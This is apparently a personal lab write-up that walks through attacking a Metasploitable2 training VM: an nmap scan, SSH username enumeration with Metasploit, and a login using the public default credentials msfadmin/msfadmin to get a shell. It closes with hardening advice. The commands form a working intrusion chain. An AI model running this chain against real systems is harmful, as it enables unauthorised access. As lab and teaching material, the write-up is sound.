# Metasploitable2 — SSH Enumeration to Shell Access

**Target:** Metasploitable2 (own lab VM, VirtualBox, Host-only network)
**Date:** 2026-12-26
**Tools:** Nmap, Metasploit Framework (msfconsole), OpenSSH client

## Objective

Enumerate services on a Metasploitable2 VM and attempt to gain access using
only publicly known information and default-credential weaknesses, as a
Foundations-phase exercise in the recon → enumeration → exploitation chain.

## Recon

Ran a full TCP port scan followed by a version/script scan:

```bash
sudo nmap -sS -p- <target IP> -oA allports
nmap -sV -sC -p <open_ports> <target IP> -oA services
```

Port 22 stood out:

```
22/tcp open  ssh  OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
| ssh-hostkey:
|   1024 60:0f:cf:e1:c0:5f:6a:74:d6:90:24:fa:c4:d5:6c:cd (DSA)
|_  2048 56:56:24:0f:21:1d:de:a7:2b:ae:61:b1:24:3d:e8:f3 (RSA)
```

**Why this matters:** OpenSSH 4.7p1 dates to 2007. A version that old is
likely to have publicly documented vulnerabilities. The 1024-bit DSA host
key is also below modern minimum key-size recommendations (2048+ bits).

## Enumeration

Checked `searchsploit` for known issues matching this version:

```bash
searchsploit openssh 4.7
```

This returned several candidates, including user-enumeration bugs
"OpenSSH 2.3 < 7.7 - Username Enumeration" . 

Used Metasploit's SSH username enumeration module to test for valid
accounts, based on the timing/response difference the bug exploits:

```
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS <target IP>
set USERNAME admin
run        # not found

set USERNAME msfadmin
run        # found
```

**Result:** `msfadmin` confirmed as a valid username.

## Exploitation

Attempted a direct `ssh` login first:

```bash
ssh msfadmin@<target>
```

This failed with a host-key negotiation error, because the OpenSSH 4.7p1
server only offers the deprecated `ssh-dss` key type, which modern OpenSSH
clients (10.x) refuse by default. 

Switched to Metasploit's own SSH client implementation, which isn't
restricted by the local system's modern SSH config:

```
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <target>
set USERNAME msfadmin
set PASSWORD msfadmin
run
```

This returned a valid session. Interacted with it:

```
sessions -i 1
whoami    # msfadmin
```

**Result:** Interactive shell obtained as `msfadmin` using default,
publicly known Metasploitable2 credentials.

## Key Lesson

A full compromise chain rarely needs a single flashy exploit. Here it was:
an old version number → a plausible enumeration bug → a confirmed valid
username → a well-known default password. Each step was small; chained
together they led to a shell. 

## Fix / Prevention

- Upgrade OpenSSH to a current, supported version.
- Remove/regenerate weak host keys; disable DSA host keys entirely.
- Disable password authentication for privileged accounts; use key-based
  auth only.
- Change or remove default/well-known credentials before any system goes
  live, even in internal environments.
- Rate-limit or alert on repeated failed logins to catch enumeration and
  brute-force attempts.

## Notes

Metasploitable2's `msfadmin/msfadmin` default credential is public,
documented knowledge about this specific training VM — it is not a secret
being disclosed here. No real-world systems, credentials, or scope outside
this authorized personal lab VM were involved.
